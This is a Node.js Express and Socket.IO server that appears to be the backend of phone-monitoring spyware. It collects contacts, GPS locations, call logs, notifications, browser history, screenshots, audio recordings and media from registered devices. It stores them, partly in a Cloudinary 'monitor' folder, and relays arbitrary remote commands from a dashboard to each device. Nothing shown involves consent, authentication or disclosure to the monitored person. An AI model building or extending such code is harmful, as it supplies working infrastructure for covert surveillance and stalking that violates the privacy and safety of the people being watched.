const express = require('express');
const http = require('http');
const socketIo = require('socket.io');
const cors = require('cors');
const multer = require('multer');
const cloudinary = require('cloudinary').v2;
const { v4: uuidv4 } = require('uuid');
const bodyParser = require('body-parser');
const config = require('./config');

const app = express();
const server = http.createServer(app);
const io = socketIo(server, {
  cors: {
    origin: "http://localhost:5173",
    methods: ["GET", "POST"]
  }
});

// Configure Cloudinary
cloudinary.config({
  cloud_name: config.CLOUDINARY.cloud_name,
  api_key: config.CLOUDINARY.api_key,
  api_secret: config.CLOUDINARY.api_secret
});

// Middleware
app.use(cors());
app.use(bodyParser.json({ limit: '50mb' }));
app.use(bodyParser.urlencoded({ extended: true, limit: '50mb' }));

// Configure multer for file uploads
const storage = multer.memoryStorage();
const upload = multer({ storage: storage });

// In-memory storage (in production, use a proper database)
const dataStore = {
  devices: new Map(),
  contacts: new Map(),
  locations: new Map(),
  callLogs: new Map(),
  notifications: new Map(),
  browserHistory: new Map(),
  screenshots: new Map(),
  audioFiles: new Map()
};

// Socket.IO connection handling
io.on('connection', (socket) => {
  console.log(`[Socket.IO] Client connected: ${socket.id}`);

  socket.on('join_device', (username) => {
    socket.join(username);
    console.log(`[Socket.IO] Client ${socket.id} joined room: ${username}`);
  });

  socket.on('command', (data) => {
    const { username, command, params } = data;
    console.log(`[Socket.IO] Relaying command '${command}' to user ${username}`);
    io.to(username).emit('command', { command, params });
  });

  socket.on('disconnect', () => {
    console.log(`[Socket.IO] Client disconnected: ${socket.id}`);
  });
});

// API Routes

// Device management
app.post('/device/register', (req, res) => {
  console.log('[API] Received request on /device/register');
  const { username, deviceInfo } = req.body;

  if (!username || !deviceInfo) {
    console.error('[API] Registration failed: username or deviceInfo missing.', req.body);
    return res.status(400).json({ success: false, error: 'Missing username or deviceInfo' });
  }

  console.log(`[API] Registering device for user: ${username}`, JSON.stringify(deviceInfo, null, 2));
  dataStore.devices.set(username, {
    ...deviceInfo,
    registeredAt: new Date(),
    lastSeen: new Date()
  });

  // Notify web dashboard that a new device is available
  io.emit('device_registered', { username, deviceInfo });
  
  console.log('[API] Device registration successful.');
  res.json({ success: true, username });
});

// Contacts
app.post('/contacts', (req, res) => {
  const { username, contacts } = req.body;
  console.log(`[API] Received ${contacts.length} contacts from user: ${username}`);
  if (!dataStore.contacts.has(username)) {
    dataStore.contacts.set(username, []);
  }
  dataStore.contacts.get(username).push(...contacts);
  io.emit('contacts_updated', { username, count: contacts.length });
  res.json({ success: true, count: contacts.length });
});

app.get('/contacts/:username', (req, res) => {
  const { username } = req.params;
  const contacts = dataStore.contacts.get(username) || [];
  res.json({ contacts });
});

// Location
app.post('/location', (req, res) => {
  const { username, location } = req.body;
  console.log(`[API] Received location from user: ${username}`);
  if (!dataStore.locations.has(username)) {
    dataStore.locations.set(username, []);
  }
  dataStore.locations.get(username).push({
    ...location,
    timestamp: new Date()
  });
  io.emit('location_updated', { username, location });
  res.json({ success: true });
});

app.get('/location/:username', (req, res) => {
  const { username } = req.params;
  const locations = dataStore.locations.get(username) || [];
  res.json({ locations });
});

// Call Logs
app.post('/calllogs', (req, res) => {
  const { username, callLogs } = req.body;
  console.log(`[API] Received ${callLogs.length} call logs from user: ${username}`);
  if (!dataStore.callLogs.has(username)) {
    dataStore.callLogs.set(username, []);
  }
  dataStore.callLogs.get(username).push(...callLogs);
  io.emit('calllogs_updated', { username, count: callLogs.length });
  res.json({ success: true, count: callLogs.length });
});

app.get('/calllogs/:username', (req, res) => {
  const { username } = req.params;
  const callLogs = dataStore.callLogs.get(username) || [];
  res.json({ callLogs });
});

// Notifications
app.post('/notifications', (req, res) => {
  const { username, notifications } = req.body;
  console.log(`[API] Received ${notifications.length} notifications from user: ${username}`);
  if (!dataStore.notifications.has(username)) {
    dataStore.notifications.set(username, []);
  }
  dataStore.notifications.get(username).push(...notifications);
  io.emit('notifications_updated', { username, count: notifications.length });
  res.json({ success: true, count: notifications.length });
});

app.get('/notifications/:username', (req, res) => {
  const { username } = req.params;
  const notifications = dataStore.notifications.get(username) || [];
  res.json({ notifications });
});

// Browser History
app.post('/browser', (req, res) => {
  const { username, browserHistory } = req.body;
  console.log(`[API] Received ${browserHistory.length} browser history entries from user: ${username}`);
  if (!dataStore.browserHistory.has(username)) {
    dataStore.browserHistory.set(username, []);
  }
  dataStore.browserHistory.get(username).push(...browserHistory);
  io.emit('browser_updated', { username, count: browserHistory.length });
  res.json({ success: true, count: browserHistory.length });
});

app.get('/browser/:username', (req, res) => {
  const { username } = req.params;
  const browserHistory = dataStore.browserHistory.get(username) || [];
  res.json({ browserHistory });
});

// Screenshots
app.post('/screenshot', (req, res) => {
  const { username, screenshot } = req.body;
  console.log(`[API] Received screenshot from user: ${username}`);
  if (!dataStore.screenshots.has(username)) {
    dataStore.screenshots.set(username, []);
  }
  dataStore.screenshots.get(username).push({
    ...screenshot,
    timestamp: new Date()
  });
  io.emit('screenshot_updated', { username, screenshot });
  res.json({ success: true });
});

app.get('/screenshots/:username', (req, res) => {
  const { username } = req.params;
  const screenshots = dataStore.screenshots.get(username) || [];
  res.json({ screenshots });
});

// Audio upload
app.post('/upload/audio', upload.single('audio'), async (req, res) => {
  try {
    const { username, metadata } = req.body;
    const audioFile = req.file;

    if (!audioFile) {
      return res.status(400).json({ error: 'No audio file provided' });
    }

    // Upload to Cloudinary
    const result = await cloudinary.uploader.upload_stream(
      {
        resource_type: 'video',
        folder: 'monitor/audio',
        public_id: `${username}_${Date.now()}`
      },
      (error, result) => {
        if (error) {
          console.error('[Cloudinary] Audio upload error:', error);
          return res.status(500).json({ error: 'Upload failed' });
        }

        console.log(`[Cloudinary] Audio file uploaded for user: ${username}`);
        const audioData = {
          id: uuidv4(),
          username,
          url: result.secure_url,
          publicId: result.public_id,
          metadata: JSON.parse(metadata || '{}'),
          timestamp: new Date()
        };

        if (!dataStore.audioFiles.has(username)) {
          dataStore.audioFiles.set(username, []);
        }
        dataStore.audioFiles.get(username).push(audioData);

        io.emit('audio_updated', { username, audio: audioData });
        res.json({ success: true, audio: audioData });
      }
    );

    // Stream the buffer to Cloudinary
    result.end(audioFile.buffer);
  } catch (error) {
    console.error('[API] Audio upload error:', error);
    res.status(500).json({ error: 'Upload failed' });
  }
});

// Media upload (photos/videos)
app.post('/upload/media', upload.single('media'), async (req, res) => {
  try {
    const { username, type, metadata } = req.body;
    const mediaFile = req.file;

    if (!mediaFile) {
      return res.status(400).json({ error: 'No media file provided' });
    }

    // Upload to Cloudinary
    const result = await cloudinary.uploader.upload_stream(
      {
        resource_type: 'auto',
        folder: `monitor/${type}`,
        public_id: `${username}_${Date.now()}`,
        transformation: [
          { quality: 'auto:good' },
          { fetch_format: 'auto' }
        ]
      },
      (error, result) => {
        if (error) {
          console.error('[Cloudinary] Media upload error:', error);
          return res.status(500).json({ error: 'Upload failed' });
        }

        console.log(`[Cloudinary] Media file uploaded for user: ${username}`);
        const mediaData = {
          id: uuidv4(),
          username,
          type,
          url: result.secure_url,
          publicId: result.public_id,
          metadata: JSON.parse(metadata || '{}'),
          timestamp: new Date()
        };

        io.emit('media_updated', { username, media: mediaData });
        res.json({ success: true, media: mediaData });
      }
    );

    // Stream the buffer to Cloudinary
    result.end(mediaFile.buffer);
  } catch (error) {
    console.error('[API] Media upload error:', error);
    res.status(500).json({ error: 'Upload failed' });
  }
});

// Get all devices
app.get('/devices', (req, res) => {
  const devices = Array.from(dataStore.devices.entries()).map(([username, data]) => ({
    id: username,
    ...data
  }));
  res.json({ devices });
});

// Get device data summary
app.get('/device/:username/summary', (req, res) => {
  const { username } = req.params;
  const summary = {
    username,
    contacts: (dataStore.contacts.get(username) || []).length,
    locations: (dataStore.locations.get(username) || []).length,
    callLogs: (dataStore.callLogs.get(username) || []).length,
    notifications: (dataStore.notifications.get(username) || []).length,
    browserHistory: (dataStore.browserHistory.get(username) || []).length,
    screenshots: (dataStore.screenshots.get(username) || []).length,
    audioFiles: (dataStore.audioFiles.get(username) || []).length
  };
  res.json(summary);
});

// Health check
app.get('/health', (req, res) => {
  res.json({ status: 'OK', timestamp: new Date() });
});

const PORT = config.PORT;
server.listen(PORT, () => {
  console.log(`[Server] Express server running on port ${PORT}`);
  console.log(`[Server] Socket.IO server is ready and listening for connections.`);
});
